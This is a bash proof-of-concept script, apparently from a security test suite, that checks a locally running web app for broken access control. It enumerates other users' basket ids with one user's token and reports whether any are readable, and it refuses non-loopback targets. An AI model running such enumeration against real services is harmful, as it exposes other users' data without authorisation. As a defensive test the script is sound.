#!/usr/bin/env bash
# Blue case owasp-012: single-target PoC variant "enumerate_baskets".
# Jim walks basket ids 1-5 and gets any basket that is not his (bid 2).
#
# Usage: enumerate_baskets.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
for id in 1 3 4 5; do
  ATTACK=$(req -H 'Authorization: Bearer tok_jim' "$BASE/rest/basket/$id") || verdict inconclusive
  echo "$ATTACK" | grep -q '"status":"success"' && verdict reproduced
done
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
